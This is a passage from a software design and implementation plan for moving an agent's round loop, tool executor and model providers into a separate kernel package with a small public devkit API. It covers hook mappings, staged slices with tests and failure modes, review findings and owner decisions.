| 4 | `env` `:763` | `ToolContext` `:1979`, `saveImages` `:2172` | **W** (prelude + tentacle's `ToolContext`); the kernel has NO env — C2 disappears |
| 5 | `systemPrompt` `:764` | `startConversation` `:1539` | **W** (the history already carries it) |
| 6 | `environment` `:770` | `environmentBlock` `:1143`, `:1347` | **W** inside the `projectHistory` hook |
| 7 | `maxIterations` `:772` | `:1944` | **K** `maxRounds` (default −1 = unlimited, the kernel's own constant; a test pins it equal to `DEFAULT_MAX_ITERATIONS`) |
| 8 | `maxTokens` `:780` | `:1948`, `overBudget` `:1952` | **K** `tokenBudget` + a caller-owned `spend` counter (tentacle passes its per-conversation `spend` WeakMap entry, `:1103`) |
| 9 | `temperature` `:781` | `:2238`, `:2753` | **K** request field |
| 10 | `requestPermission` `:783` | `PermissionGate` ctor `:1159` | **X** `authorize` (tentacle: the gate over the ONE broker) — devkit `approve` |
| 11 | `hooks` `:785` | gate, pipeline, `turnEnd` `:2582`, `turnStart` `:2087` | **W** prelude (`turn_start`); **K** `onWouldEnd` async hook (awaited BEFORE the sync drain, as `:2577-2581`); **X** (`tool_call` in authorize, `tool_result` in transform) |
| 12 | `onTurnFinished` `:792` | `finally` `:1916-1920` | **W** (`runMessages` wrapper, unchanged) |
| 13 | `attachments` `:799` | requests `:2240`, `:2757`, context count | **K** request `attachments` (`AttachmentSource` moves to the kernel) |
| 14 | `attachmentFiles` `:807` | `:2171` | **W** prelude (`saveImages`) |
| 15 | `toolImages` `:813` | `ToolContext.images` `:1983`, `oldImagesOnDemand` `:1393` | **W** (`ToolContext`, `projectHistory`) |
| 16 | `imageTokens` `:818` | counter ctor `:1152` | **W** (context features' counter) |
| 17 | `artifacts` `:824` | `ToolContext` `:1982` | **W** |
| 18 | `askHooksTrust` `:826` | `:2013` | **W** prelude |
| 19 | `jobs` `:829` | ctor `:1165`, `ToolContext` `:1980` | **W** (exit collection) + **K** `betweenRounds` hook (tentacle: `flushMidTurn` `:2200`, `:2618`) |
| 20 | `agentJobs` `:834` | ctor `:1166-1171`, `:1959`, `:1965` | **W** prelude + same `betweenRounds` hook |
| 21 | `resultTransforms` `:837` | `transformResult` `:4006` | **X** `transform` |
| 22 | `skills` `:843` | ctor `:1153`, `runUserSkill` `:2037` | **W** prelude |
| 23 | `skillListing` `:845` | ctor `:1154` | **W** |
| 24 | `capabilities` `:853` | `readCapabilities` per round `:2212` | **W** inside `toolsForRound`/`projectHistory`; **X** hidden-call refusal (`hiddenCallRefusal` `:1475`) |
| 25 | `rescanSkills` `:860` | `refreshUserSkills` `:1507` | **W** (not the loop) |
| 26 | `now` `:867` | `ThinkingClock` `:2317`, tool timing `:4074` | **K** `now` option |
| 27 | `trace` `:873` | `ModelRoundTrace` `:2319` | **K** `observeRound(request) → { see(event), finish(ok) }` hook (tentacle: trace + `ThinkingClock`) |
| 28 | `contextAwareness` `:880` | `noteContextUsage` `:2227` | **K** `beforeRequest` hook (tentacle: prune + context line) |
| 29 | `contextBudget` `:903` | `planRequest` `:2250`, `:2300`, `:2765` | **K** `planRequest` hook (may clamp `maxTokens` or refuse pre-flight) |
| 30 | `autoCompact` `:912` | `recoverContext` `:2271`, `:2402`, `:2486` | **K** `onContextFull` hook → `retry` / `cancelled` / `fail` (today's `LadderOutcome` `:973`) |
| 31 | `contextPrune` `:913` | `maybePrune` `:2226`, `requestHistory` `:1382` | **K** `beforeRequest` + `projectHistory` |
| 32 | `contextReset` `:930` | `runContextReset` `:3604`, gate `:2256` | **X** (intercepted call) + the executor's round outcome `resetBudget` (today `"context_reset"` `:2694` → `budgetFrom`) |
| 33 | `toolExecution` `:939` | `:3129-3130` | **X** kernel option `toolExecution {mode, maxParallel}` (generic) |
| 34 | `subagentExecution` `:947` | `:3137-3140` | **X** `laneOf(call)` hook (tentacle: the `agent_task` lane) |
| 35 | `grants` `:955` | gate ctor `:1161` | **X** inside `authorize` |
| 36 | `spillScope` `:960` | `spillId` `:4055` | **X** inside `transform` |
| 37 | `toolOutput` `:966` | spill `:4006`ff | **X** inside `transform` |

The non-config inputs too: `runMessages`' `drainSteering` → **K** `drain`
(synchronous); `RunOptions` (`agent.ts:192`): `resumeFrom`, `skill`,
`askHooksTrust`, `newFrom`, `userMessage`, `steer` → **W** prelude;
`beforeRun`/`beforeResumedCall` → **X**; `voice`/`voiceMark` → **W** inside
`projectHistory` + a **K** `requestExtras(round)` hook (the per-round
`reasoning` knob, `:2160`); `statusLine` → **W** `projectHistory`. The
assistant message is built by a **K** `makeAssistant(base)` hook so tentacle's
facts (`thinking.fact()`, reasoning echo, `:2551`) ride on it — the kernel is
generic over the message type `M extends KernelMessage`.

**Side channels the field table does not show (plan review F3) — mapped too:**

| Today | Where | Maps to |
|---|---|---|
| `hooks.notifyModelRequest` via `notifyModelRequest` | `:3099`, called `:2318`, `:2778` | **K** `onRequest(round \| "final", request)` — synchronous notify, called at exactly those two points |
| `hooks.turnEndNotify` via `notifyTurnEnd` | `:3089`, 14 call sites (every `cancelled` / capped / budget exit) | **K** `onStop(reason)` — synchronous, called immediately before each kernel `turn_end` yield whose reason is not `end_turn`, as today (`:2675-2678`) |
| `await this.serverWindow()` | `:2184` (the round's one await, before the drain) and `:2769` | **K** `roundContext()` — the ONE async hook at round top, before `drain`; its value is handed to `beforeRequest` / `planRequest` / `projectHistory` (prune, context line, budget) |
| `privacy_notice` from `offerNotice` | `:2217-2223` | `toolsForRound` returns `{ tools, events }`; the kernel yields `events` right after it, before `beforeRequest` (today's order) |
| `anchorContext(messages, sent, usage)` / `addSpend` | `:2343-2344` (`sent` from request build) | **K** `onUsage(usage, round)` receives the round handle; `sent` is captured by tentacle's `projectHistory` hook and kept on that handle (`observeRound` gets it too) |

**Nothing maps to "inline in a second loop"** — the hook seam is wide enough.
Kernel hooks: `roundContext` (async, round top), `drain` and `betweenRounds`
(both **synchronous**), `toolsForRound`, `projectHistory`, `beforeRequest`,
`planRequest`, `requestExtras`, `onRequest`, `observeRound`, `onUsage`,
`onContextFull`, `makeAssistant`, `onWouldEnd` (async, before the window),
`onStop` (sync), and the executor's `authorize`, `transform`, `laneOf`. All
optional; with none set the kernel is the devkit loop. Scope (F10): `laneOf`,
the `contextReset` interception and the `resetBudget` outcome are accessory
concepts — exported only from `./internal`, never from the public façade.

### Design

**Package layout** (`packages/kernel`, no `@tentacle/*` dependency, Web APIs
only: `fetch`, `ReadableStream`, `TextDecoder`, `crypto.subtle`,
`crypto.randomUUID`; no Zod at runtime).

- `model.ts` — `ModelProvider`, `ChatRequest` (kernel fields only; tentacle's
  `ChatRequest` in core `extends` it with `priority`/`onSlot`), `StreamEvent`,
  `ToolCall`, `Usage`, `ModelStopReason`, `ReasoningRecord`,
  `AttachmentSource`, `ImageRef` (= `AttachmentRef`'s shape), `KernelMessage`
  (`role`, `content`, `toolCalls?`, `toolCallId?`, `isError?`,
  `attachments?`, `reasoning?`). Core's `ChatMessage` `extends KernelMessage`.
- `providers/` — `openai.ts`, `anthropic.ts`, `anthropic-cache.ts`, `sse.ts`,
  `tool-call-stream.ts`, `retry.ts`, `images.ts`, `json-schema-2020.ts`,
  `sampling-fields.ts`, `server-facts.ts` (moved with `git mv`, history kept;
  each old path keeps a one-line shim `export * from "@tentacle/kernel/internal/<file>"`
  so deep test imports still resolve — S1),
  plus the pure helpers they need (`tool-call-leak.ts`, `dsml.ts`,
  `wireArguments`, `tokenCount`, the image cap/sniff helpers).
- `tool.ts` — `KernelTool { name; description; parameters: JsonSchema;
  validate?(input): {ok, value} | {ok:false, error}; execute(input, ctx:
  {signal, toolCallId}) }`. Zod is an adapter (`zodTool`) in a subpath
  (`@…/zod`) with Zod as an optional peer.
- `loop.ts` (S2a) — `runLoop<M, E>(input, hooks): AsyncGenerator<E | KernelEvent,
  void>`: the round loop of `agent.ts:2175-2850`, moved, with the boundaries
  above as hook calls. Kernel-owned behaviour (generic, local-model robust):
  cancellation at every boundary, leak re-ask, `length` re-ask, empty-round
  nudge, cut-tool-call error, no-stop-reason error, the no-tools final round
  at the cap, token budget stop.
- `executor.ts` (S2b) — the round executor of `agent.ts:3122-4290`:
  scheduling (`round-plan.ts`), lanes, `EventQueue`, parse/validate →
  `authorize` → `execute` → `transform` → tool message, error → `isError`
  result. One executor for tentacle and the devkit.

**Tentacle side.** `Agent.runTurn` keeps its prelude (`:1935-2174`) and then
`yield* runLoop(...)` with hooks bound to its private methods (all of which
already exist: `projectedTools`, `requestHistory`, `maybePrune`,
`noteContextUsage`, `planRequest`, `recoverContext`, `flushMidTurn`, …).
`AgentEvent` (`agent.ts:565`ff) stays exactly as it is: kernel events are a
subset with identical shapes (`text`, `reasoning`, `tool_start`,
`tool_result`, `usage`, `turn_end`, `history_commit`, `turn_notice`,
`context_note`, `dsml_leak`, `empty_turn`); tentacle-only events come from
hooks. **No wire change**: no `protocol.d/` note, `client/mapping.ts`
untouched.

**Public façade (S3).** `runAgent`, `createOpenAICompatible`,
`createAnthropic`, `defineTool`, the narrow `Message`/`ContentPart` (eval §2),
over the SAME kernel. Image bytes (`{type:"image", data, mimeType}`) are turned
into `ImageRef`s (sha-256 id) + an in-memory `AttachmentSource`, so the
devkit uses tentacle's one image wire path (C12) — no second one. The hook API
stays out of the public entry (a private `/internal` subpath for tentacle)
unless the owner decides otherwise.

### Slices

Merge order S0 → S1 → S2a → S2b → S3 → S4. Each slice is merged on its own
(the orchestrator's merge step, AGENTS §10), on this branch or a
`feat/tentacle-devkit-s<N>` sub-branch (the `mobile-pairing` precedent).
**S0 stands alone**: it needs nothing else and commits to nothing else.

#### S0 — providers Web-runtime clean

`Size: S · Blast: cross-module · Suited: any model, standard Review`

- Files: `packages/providers/src/images.ts` (`createHash` → `crypto.subtle`
  digest, hex-compare; `Buffer.from(...).toString("base64")` → a pure
  `bytesToBase64` in new `packages/providers/src/base64.ts`;
  `DESKTOP_FRAME_TOOL_NAMES` → a `frameTools` parameter of `selectToolImages`
  `:192` / its callers, **default unchanged** = `DESKTOP_FRAME_TOOL_NAMES`, so
  no behaviour moves — S0 therefore still leaves the desktop NAME as the
  default inside the web entry; C11's desktop half (a `[]` kernel default)
  lands in S1); new `packages/providers/src/web.ts` (entry: `sse`,
  `tool-call-stream`, `openai-provider`, `anthropic-provider`, `images`,
  `retry` — never `connect-timeout`, `select-provider`, `list-models`,
  `decision-http`, `local-gate`); `packages/providers/package.json` (`exports`
  `"./web"`); new `packages/providers/test/web-runtime.test.ts`.
- Failure modes: `crypto.subtle` missing (browser non-secure context) → the
  request FAILS LOUD with a typed `ImageVerifyUnavailableError` ("images need
  Web Crypto: serve from https or localhost") before anything is sent — never
  a silent skip of every image, never sent unverified (Bun/Node always have it:
  no behaviour change there); a real hash mismatch is still skipped as today
  (`:475-477`); base64 encoder differs from `Buffer` → pinned by a property test
  over random bytes incl. 0/1/2 remainders against `Buffer`; the image
  `async` change reorders reads → the loop over refs is already sequential
  `await` (`:473-479`).
- Tests: `web-runtime.test.ts` — (a) walks the static import graph from
  `web.ts` across `providers/src`, the `core/src` files it reaches AND the
  `protocol/src` files those reach (core imports protocol at runtime) and asserts no
  `node:`/`bun:` specifier and no `Buffer`/`process` identifier; (b)
  `Bun.build({ target: "browser" })` of `web.ts` succeeds with no `node:`
  polyfill in the metafile inputs. **Red first** on today's code: (a) fails on
  `images.ts:20`/`:478`; plus `images.test.ts`-style case with `crypto.subtle`
  stubbed undefined → expects the typed error (red today: today's code uses
  `node:crypto` and would not throw). All existing `providers/test` (36 files, incl.
  `images.test.ts`, `desktop-frame-budget.test.ts`, `openai-images.test.ts`)
  unchanged and green.
- Changelog: none (internal).

#### S1 — kernel package: contract + the two providers + tools

`Size: M · Blast: load-bearing (the ModelProvider seam the pod tunnel uses) · Suited: strong model, fresh-context Review`

- Files, in order: new `packages/kernel/{package.json,src/index.ts,src/model.ts,
  src/tool.ts,src/zod.ts}`; `git mv` of the provider modules listed in Design
  + the pure core helpers into `packages/kernel/src/`; `packages/core/src/model.ts`
  (types imported from the kernel; `ChatMessage extends KernelMessage`,
  `ChatRequest extends` the kernel's), `packages/core/src/index.ts` (re-export
  the moved helpers under the same names), `packages/core/package.json` (dep);
  `packages/providers/src/index.ts` + `web.ts` (re-export the kernel providers,
  keep `select-provider`/`connect-timeout`/`list-models`/`local-gate`/
  `decision-http`; the kernel default of `frameTools` becomes `[]`, and
  `@tentacle/providers` does NOT plain-re-export `selectToolImages` /
  `selectToolImageIds` / the providers: it exports wrappers that BIND
  `DESKTOP_FRAME_TOOL_NAMES`, so `desktop-frame-budget.test.ts:50`
  (`selectToolImages(messages)` via `../src/index.ts`) keeps desktop selection
  unchanged); one-line shim files at every moved module's old path
  (`providers/src/{anthropic-provider,openai-provider,anthropic-cache,json-schema-2020,server-facts,sse,tool-call-stream,retry,images,sampling-fields}.ts`,
  `core/src/{dsml,tool-call-leak,image-sniff,jpeg-decode}.ts` — the deep test
  imports: 15 in `providers/test`, 4 `core/test` files);
  `tsconfig.json` `paths`; `AGENTS.md` §6 package count 16 → 17 (a fact edit
  riding the code). `packages/kernel/test/journey.test.ts` written here, RED; and
  `packages/kernel/src/run.ts` stub (`runAgent` → rejects `not implemented`).
- Failure modes: a structural type drift between `ImageRef` and
  `AttachmentRef` → a type test asserts assignability both ways; a tentacle
  import that silently resolves to a different symbol → the moved names are
  re-exported, not redefined (one definition, `grep` guard in the test); a
  kernel module importing `@tentacle/*` or `node:*` → the S0 graph test
  re-pointed at `packages/kernel/src/index.ts`; Zod version clash for a
  consumer → no runtime Zod in the kernel entry (asserted by the graph test).
- Tests: every existing `providers/test` and `core/test` unchanged — this
  holds only because of the shims above (deep imports such as
  `../src/anthropic-provider.ts` ×6, `../src/openai-provider.ts` ×3 resolve to
  the shim) and the frame-binding wrappers; a shim removed later is its own
  task, with its test edits; new `kernel/test/tool.test.ts` (JSON-Schema tool validate path,
  Zod adapter), `kernel/test/web-runtime.test.ts`. Red: the graph test against
  the new entry before the moves (it imports `@tentacle/core`).

#### S2a — the round loop into the kernel

`Size: L · Blast: load-bearing (the agent loop) · Suited: strong model, mandatory fresh-context Review red-teaming the steering no-await window and the single broker`

- Step 1, **on the unchanged loop, first commit**: `packages/agent/test/loop-golden.test.ts`
  + `packages/agent/test/fixtures/loop-golden/*.json`: for ~18 scripted
  scenarios (the `ScriptedProvider` pattern) record (i) the full `AgentEvent`
  sequence, (ii) the final `messages` array, (iii) every `ChatRequest` handed to
  `model.stream` (minus `signal`), (iv) an ordered **side-effect call log**
  interleaved with the events: `hooks.notifyModelRequest`,
  `hooks.turnEndNotify`, `hooks.turnEnd`, `hooks.turnStart`, `trace` spans,
  `onTurnFinished`, `agentJobs.userMessage`, `requestPermission` (a recording
  `HookRunner`/`TraceSink`/broker). Determinism: every fixture injects `now`
  (a counter clock) so `thinking.fact()` and tool `durationMs` are stable, and
  a fixed `serverContextWindow`. Scenarios: plain answer; one tool round;
  parallel tools; an `agent_task` lane group (`subagentExecution` parallel);
  permission deny; cancel mid-stream; cancel during a tool;
  leak re-ask; truncation re-ask; empty nudge ×2 then `empty_turn`;
  `max_iterations` final round; `max_token_budget`; context-full ladder retry +
  fail; `context_reset`; steering mid-turn + late; `turn_end` hook continue;
  resume from a suspended call; provider error after streamed text; voice
  `reasoning: "off"` first round; the pre-flight `contextReset` gate
  (`:2256`); a `turn_start` hook note (the plan said `session_start`: `agent.ts` has none — Review S2a finding 5); a `privacy_notice` (`offerNotice`);
  `serverWindow` smaller than the configured window. Green on the old code by
  construction.
- Then: `packages/kernel/src/loop.ts`, `packages/kernel/src/executor-min.ts`
  (temporary minimal sequential executor for the devkit — removed in S2b),
  `packages/agent/src/agent.ts` (`runTurn` round loop → `yield* runLoop`),
  `packages/agent/package.json` (dep), `packages/kernel/src/run.ts` (the S1
  stub becomes a minimal internal `runAgent` over `runLoop` +
  `executor-min.ts`) and `packages/kernel/src/inline-images.ts` (bytes →
  `ImageRef` + in-memory `AttachmentSource`, needed by journey assertion (a));
  both internal until S3 wraps them in the public façade. `@tentacle/agent`
  keeps its own `runToolCalls` passed as the executor in S2a.
- Failure modes: an added `await` in the would-end window → the daemon test
  `integration.test.ts:475` and a kernel test that asserts no **macrotask**
  fits between the `drain`/`betweenRounds` calls and the `turn_end` yield (a
  `setTimeout(0)` queued from inside `drain` must fire AFTER `turn_end` is
  observed); microtask gaps (the `yield`s) are inherent today and not asserted;
  hook order drift → goldens; a hook throwing → propagates exactly as the
  inline code threw (same `finally` in `runMessages`, `:1916`), golden
  "provider error" covers it; cancellation between hooks → every boundary keeps
  its `signal.aborted` check (goldens: two cancel scenarios); generator early
  return by the consumer (`return()` at a yield) → the existing
  history-validity tests (`history-validity-e2e.test.ts`,
  `tool-loop-finally.test.ts`) unchanged.
- Tests: goldens byte-identical; kernel `loop.test.ts` (devkit-level: no hooks
  at all → plain loop; each stop reason); journey goes GREEN here.
  Non-vacuity: two mutations must turn goldens red — swap `history_commit`
  and the first `tool_start`; insert `await new Promise((r) => setTimeout(r, 0))`
  after the late `drain()` (a MACROTASK — `await Promise.resolve()` would be a
  microtask and leave the test green, plan review F1) — must turn
  `integration.test.ts:475` and the kernel window test red; and make
  `betweenRounds` await `new Promise((r) => setTimeout(r, 0))` in the same
  place (a macrotask; merely `async` adds only a microtask, plan review round 2
  nit 1) → same two tests red. The primary guard is the type: `betweenRounds`
  returning a Promise fails `bun run typecheck`.

#### S2b — one executor

`Size: L · Blast: load-bearing · Suited: strong model, mandatory fresh-context Review`

- Files: `packages/kernel/src/executor.ts` (from `agent.ts:3122-3603`,
  `:4006-4290` transform/timing/authorize/execute, `round-plan.ts`, `event-queue.ts` moved with
  `git mv`); `packages/agent/src/agent.ts` (supplies `authorize` =
  `authorizeCall`/`PermissionGate`, `transform` = result pipeline + spill,
  `laneOf`, `contextReset` interception); delete `executor-min.ts`.
- Failure modes: the single broker decoupled → two ways: (i) tentacle binds
  something other than its `PermissionGate` over the ONE broker, (ii) the
  kernel ignores the caller's `authorize`. The devkit's allow-all default
  applies only when no `authorize`/`approve` is passed (as `allowAll` today,
  `agent.ts:1159`) — tentacle always passes one, so that default is never what
  protects tentacle; pinned by the existing cli single-broker regression test
  (a separate daemon-side broker spy) unchanged; parallel-group ordering →
  `parallel-tools.test.ts`, `parallel-agents.test.ts` unchanged + goldens.
- Tests: goldens identical; mutations (each must turn the single-broker test
  and `permission.test.ts` red): (i) in `agent.ts` bind `authorize` to
  `allowAll` instead of the `PermissionGate`; (ii) in the kernel executor call
  the built-in allow-all instead of the caller's `authorize`. (A kernel-default
  mutation alone is vacuous: tentacle never reaches it — plan review F7.)

#### S3 — public API at `0.x`

`Size: M · Blast: cross-module (build + CI) · Suited: strong model, standard Review`

- Files: `packages/kernel/src/public.ts` (façade: `runAgent`, `createOpenAICompatible`,
  `createAnthropic`, `defineTool`, `Message`/`ContentPart` ↔ `KernelMessage`
  mapping over S2a's `run.ts` / `inline-images.ts`), `packages/kernel/package.json`
  (`private: false`, `exports` `.` / `./zod` / `./internal`, compiled ESM +
  `.d.ts` build script), `scripts/` API-report test in `bun run check`
  (snapshot of the public `.d.ts`), a CI job running the journey on Node ≥ 20,
  Bun and one edge runtime. Changelog fragment `changelog.d/tentacle-devkit.added.md`.
- Decisions 2–4 decided (owner 2026-12-26/27). Planned in «### Implementation — S3» (split S3a / S3b).

#### S3c — compaction in the devkit (owner 2026-12-27)

`Size: L, split S3c-1 / S3c-2 · Blast: load-bearing (S3c-1 moves tentacle's compaction core) · Suited: strong model, mandatory fresh-context Review, harness bench before merge`

- `runAgent({ compact: "auto" })` and `contextWindow?: number` on both
  factories, over tentacle's own compaction moved into the kernel. Planned in
  «### Implementation — S3c».

#### S3d — OpenAI Responses provider (queued after S3c; owner 2026-12-27 «Si»)

`Size: M · Blast: cross-module (a new ReasoningBody variant) · Suited: strong model, standard Review` — stub, not planned yet.

- `createOpenAIResponses({ model, apiKey, baseURL?, … })` over `POST /responses`
  (streamed), so OpenAI's reasoning models give reasoning back. Their
  encrypted reasoning items (`include: ["reasoning.encrypted_content"]`,
  `store: false`) are kept on the assistant message as the opaque public
  `Reasoning` and re-sent, unchanged and only to this provider, across tool
  rounds and turns — the rule `reasoning` already follows (`kernel/src/model.ts:60-69`,
  `ReasoningRecord.source`).
- Needs a new `ReasoningBody` variant (`kernel/src/model.ts`). That type is
  also in tentacle's session log and its token counter
  (`core/src/token-counter.ts` `countReasoning`), so the plan must cover the
  counter (count no ciphertext as prompt text, like Anthropic's signature),
  the log's unknown-variant rule (AGENTS §7 on-disk records) and the public
  `Reasoning` round-trip through `JSON.stringify`.
- **Not decided:** the `endTurn` tool option (`{ content, endTurn: true }`,
  FAQ 27/12). It is NOT part of S3d unless the owner decides it.

#### S4 — the first outside consumer

`Size: M · Blast: contained (outside this repo) · Suited: any model; live use recorded`

- A real app on the PUBLISHED package from outside the monorepo, both APIs,
  one image upload, ≥ 2 tools; the live use recorded in Execution (AGENTS §10
  «Live use before done»). Gated by decision 1.

### Behaviour preservation (owner rule: core changes need a harness bench)

1. **Every current test unchanged.** Acceptance for S1, S2a, S2b:
   `git diff --stat main -- packages/agent/test packages/providers/test
   packages/core/test packages/daemon/test packages/cli/test` shows only ADDED
   files (the goldens, new kernel tests). The agent `test(` count measured at
   execution start stays. For S1 this holds only through the old-path shims and
   the frame-binding wrappers (F5/F6); without them it is false.
2. **Golden traces** (S2a step 1) frozen before the refactor: events, pushed
   messages and outbound requests byte-identical through S2a and S2b.
3. **Harness bench vs `main`** before merging S2a and again before S2b: the
   orchestrator runs `harness-compare` (private; referenced by name only)
   with a `main` arm and a branch arm on the same model and task set; no
   regression beyond the run-to-run noise on pass rate, rounds and tokens. The
   result goes into Execution. An S1 bench is also run (the provider modules
   move), but S1 is not blocked on it unless the request goldens of
   `providers/test` change — they must not.
4. Full `bun run check` green at every slice merge, lint baseline clean
   (AGENTS §6).

### Core user journey + journey test

**Journey:** *a developer's server route runs `runAgent` with an image and a
tool against an OpenAI-compatible endpoint (and Anthropic) → the model calls
the tool, gets its result and answers → the route streams `text`/`tool_*`
events and ends with `end_turn`.* The second principal is the model server,
faked at its real boundary (the injected `fetch` serving recorded SSE, the
pattern of `providers/test/*-provider.test.ts`).

`packages/kernel/test/journey.test.ts`: for each API, assert (a) the image
bytes arrive base64 in the first request body, (b) the tool received the
parsed args and its result is in the second request, (c) the event sequence,
(d) `stop: "end_turn"`; plus cancel via `AbortSignal` mid-stream → `cancelled`
and no half-written assistant message. Written in S1 against a `runAgent` that
rejects `not implemented` (red on the assertion, not on an import), green in
S2a (the internal `runAgent` + `inline-images.ts` land there), re-pointed at
the public façade and the compiled package in S3. Mutation: drop the tool result
from the history → (b) red.

Tentacle's own journey (TUI turn over RPC, the one session path, AGENTS §7)
is already gated by `daemon/test/integration.test.ts` and
`cli/test/acp-journey.test.ts` — run unchanged at every slice. Cross-cutting
rules this crosses: the single broker (S2b), the steering no-await window
(S2a), persistence commit points (`history_commit` order, goldens), the
model-stays-on-laptop seam (S1 type identity). Not crossed: the wire protocol
(no `AgentEvent` change), auto-accept, forward-compat update classes.

### Open owner decisions (and the slice each gates)

1. **The first outside consumer** (which real app) — gates **S4** (owner
   verdict; S0–S3 may proceed).
2. ~~Public name + npm scope~~ — **decided**: `@tentacle-so/devkit` (owner 2026-12-26).
3. ~~`0.x` stability promise~~ — **decided**: `0.x`, breaking minors allowed, always in the release notes (owner 2026-12-27).
4. ~~Is the hook API public?~~ — **decided: no** (owner 2026-12-27, as recommended; reversible until the first publish). Public surface = the façade only; tentacle uses a private `./internal` that is workspace-only and does NOT ship (justified in «Implementation — S3»).
5. **Who runs the harness bench and on which model** (GPU time) — gates the
   merge of **S2a** and **S2b**.

Decided in this plan (not owner questions): JSON Schema first, Zod as an
optional adapter; the executor unified in S2b before anything is published.

### Notes / debt

- Between S2a and S2b the kernel carries a minimal executor beside tentacle's.
  It is never published (S3 is gated on S2b) and is deleted in S2b.
- `subagent.ts` keeps its out-of-scope tool names (correction 1): it is a
  tentacle wrapper over `Agent`, not kernel code.
- `ChatMessage`'s 10 tentacle fields and `Tool`'s tentacle fields (C8/C9) stay
  tentacle-side; nothing of them reaches the public surface.
- **S3 debt (Review S2a finding 3): the loop hook shape is fitted to a microtask
  count.** `sizeRequest`, `wouldEndContinue`, `onRetry` and `resetsBudget` exist only
  so each awaited hook is awaited once on the caller's own promise — which keeps
  `daemon/test/integration.test.ts:888` (in-memory channel) at its microtask count
  before `model.stream` (it tolerates one extra microtask, fails at two — second
  review finding 3). Await parity is partial anyway: last drain → `turn_end` seen
  went 3 → 4 microtasks (the extra `yield*` layer); no macrotask fits. The real
  guarantee (no MACROTASK in the steering window) does not need them. S3 must not
  freeze them as public hook surface without that reason written next to them (or
  must reshape them, re-pinning that test's intent). The golden that pinned
  microtasks hardest, the UNGATED `agent-task-lane` (`97557603f`, flipped by one
  extra `await Promise.resolve()` at round top), is replaced by the gated one
  (`8604b7492`, completion order) in S2a round 3.
- **S3 debt (Review S2a finding 4): `runAgent`'s `result` never settles** when the
  consumer `break`s early or never iterates (`kernel/src/run.ts`, no `finally`
  settle). Internal until S3; the façade decides (settle on `return()`, or drive the
  run from `result` too).
- **S3 debt (second review S2a finding 5): `runLoop` with no `runTools` hook**
  leaves the round's tool calls unanswered and loops (unlimited by default) —
  `kernel/src/loop.ts`, end of the round. Unreachable today (`runAgent` and tentacle
  always pass one); S3 should require it or fail loudly.

### Plan revision 1

*— claude-opus-5-5, 2026-12-26*

Answers «## Plan review» (REQUEST-CHANGES). Every finding is accepted; none is
rebutted. Re-checked in the source: `notifyTurnEnd` has 14 call sites + its
definition (`grep -c` = 15); `privacy_notice` at `agent.ts:2217-2223`; deep
imports in `providers/test` (`anthropic-provider.ts` ×6, `openai-provider.ts`
×3, `anthropic-cache.ts` ×2, `json-schema-2020.ts`, `server-facts.ts`, …) and
the 4 `core/test` files (`dsml`, `tool-call-leak`, `image-sniff`,
`jpeg-decode`); `ls agent/test/*.ts` = 111, `ls providers/test/*.ts` = 36.

| # | Finding | Resolution (where) |
|---|---|---|
| F1 | Steering-window mutation `await Promise.resolve()` is a microtask, vacuous; "no microtask gap" is unsatisfiable | Mutation is now `await new Promise((r) => setTimeout(r, 0))`; the kernel window test asserts **macrotask** only (a `setTimeout(0)` queued inside `drain` fires after `turn_end`); the load-bearing text says why microtask gaps are inherent (`:2620-2623`, `:2843-2846`). — Load-bearing assumption; S2a failure modes + tests |
| F2 | `betweenRounds` runs in the window (`:2618`) but was not typed sync | `drain` AND `betweenRounds` are synchronous hooks; an extra mutation makes `betweenRounds` async → red. — Load-bearing assumption; hook list; S2a tests |
| F3 | Mapping incomplete: `notifyModelRequest`, `turnEndNotify`/`notifyTurnEnd`, `serverWindow` await, `privacy_notice`, `anchorContext`'s `sent` | New table «Side channels»: `onRequest`, `onStop`, `roundContext` (the one async round-top hook, before `drain`), `toolsForRound → { tools, events }`, `onUsage` with a round handle carrying `sent`. — Mapping section |
| F4 | Goldens miss side effects and determinism; scenarios missing | Goldens add (iv) an ordered side-effect call log (notify hooks, `turnEnd`, `session_start`, trace, `onTurnFinished`, `agentJobs.userMessage`, broker); fixtures inject `now` and a fixed server window; scenarios added: `agent_task` lane group, pre-flight `contextReset` gate (`:2256`), `session_start`, `privacy_notice`, `serverWindow` < configured. — S2a step 1 |
| F5 | S1 `git mv` breaks "providers/core tests unchanged" (deep imports) | One-line shims at every moved module's old path (re-exporting the kernel's `./internal/*`); the "unchanged" claim is now stated as holding ONLY through them. — Design, S1 files + tests, Behaviour preservation 1 |
| F6 | Kernel `frameTools` default `[]` breaks `desktop-frame-budget.test.ts:50` | `@tentacle/providers` exports wrappers that bind `DESKTOP_FRAME_TOOL_NAMES` instead of plain re-exports. — S1 files |
| F7 | S2b single-broker mutation vacuous (tentacle always passes `authorize`) | Two mutations instead: tentacle binds `allowAll` in place of the `PermissionGate`; the kernel executor ignores the caller's `authorize`. Each must turn the single-broker test + `permission.test.ts` red. — S2b |
| F8 | Journey "GREEN in S2a" but `runAgent` + inline bytes were S3 | `run.ts` stub in S1; internal `runAgent` + `inline-images.ts` land in S2a; S3 only wraps them in the façade. — S1, S2a, S3 files; journey section |
| F9 | S0 `crypto.subtle` missing → silent loss of all images; graph test skips `@tentacle/protocol` | Fail loud: typed `ImageVerifyUnavailableError` before sending, with a red-first test stubbing `crypto.subtle`; the graph test walks `protocol/src` too. — S0 |
| F10 | Counts; S0 leaves the desktop name; accessory executor concepts | Counts corrected (111 files, ≈1370 `test(`, 36 provider test files, ~270 `new Agent(` test files); S0 states the desktop default stays until S1; `laneOf` / `contextReset` interception / `resetBudget` are `./internal` only, never the façade. — Preconditions, S0, hook list |

Reviewer's note taken: S2a/S2b code review should use a different model from
the planner (shared blind spots).

### Implementation — S3

*— claude-opus-5-5, 2026-12-27*

> **Amended by «#### S3 plan revision 1» (end of this section). Where the two differ, the revision wins.**

Plan for slice S3 per AGENTS §8, checked against the source at `1916a3e05`
(S0–S2b merged). Binding owner decisions: name `@tentacle-so/devkit`, `0.x`,
npm trusted publishing (no long-lived token in CI), decision 4 (the hook API
stays private; the public surface is only the façade). **S3 is split in two
mergeable sub-slices**, because one half changes the kernel's shared loop and
executor and the other is build/CI only:

| Sub-slice | What | Size · Blast · Suited |
|---|---|---|
| **S3a** | The S3 debt closed in the kernel; the façade over `run.ts` / `inline-images.ts`; the `.` / `./internal` split; tentacle moved to `./internal`; the API-report test | `M · load-bearing` (touches `loop.ts` / `executor.ts`, which tentacle runs) · strong model, **mandatory fresh-context Review** |
